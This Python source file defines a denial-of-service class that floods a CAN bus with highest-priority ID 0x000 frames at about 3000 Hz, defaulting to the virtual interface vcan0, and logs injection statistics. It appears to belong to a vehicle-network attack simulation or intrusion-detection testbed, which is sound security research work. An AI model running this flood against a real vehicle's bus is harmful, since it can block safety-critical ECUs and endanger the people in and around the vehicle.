"""DoS / Bus Flooding Attack - Flood the bus with highest-priority ID."""
import time
from .base_attack import BaseAttack, AttackResult


class DoSAttack(BaseAttack):
    """Flood the bus with highest-priority ID to deny service.

    Uses ID 0x000 (highest priority in CAN arbitration) to
    prevent legitimate ECUs from winning bus access.
    """

    def __init__(self, interface: str = "vcan0",
                 flood_id: int = 0x000,
                 rate_hz: float = 3000.0):
        """Initialize DoS attack.

        Args:
            interface: CAN interface name
            flood_id: CAN ID to use for flooding (default: 0x000)
            rate_hz: Flood rate in Hz (default: 3000)
        """
        super().__init__(interface)
        self.flood_id = flood_id
        self.payload = b'\x00' * 8
        self.interval = 1.0 / rate_hz

    def execute(self, duration_s: float = 5.0) -> AttackResult:
        """Execute DoS attack for specified duration.

        Args:
            duration_s: Attack duration in seconds

        Returns:
            AttackResult with attack statistics
        """
        count = 0
        start = time.time()
        end_time = start + duration_s

        while time.time() < end_time:
            if self._send(self.flood_id, self.payload):
                count += 1
            # Minimal sleep for maximum flood rate
            # On vcan, sleep(0) yields to scheduler
            time.sleep(max(0, self.interval))

        actual_rate = count / duration_s if duration_s > 0 else 0

        return AttackResult(
            attack_type="dos",
            start_time=start,
            end_time=time.time(),
            frames_injected=count,
            injected_ids=[self.flood_id],
            description=f"DoS flood with ID 0x{self.flood_id:03X}, "
                       f"{count} frames ({actual_rate:.0f} fps)"
        )
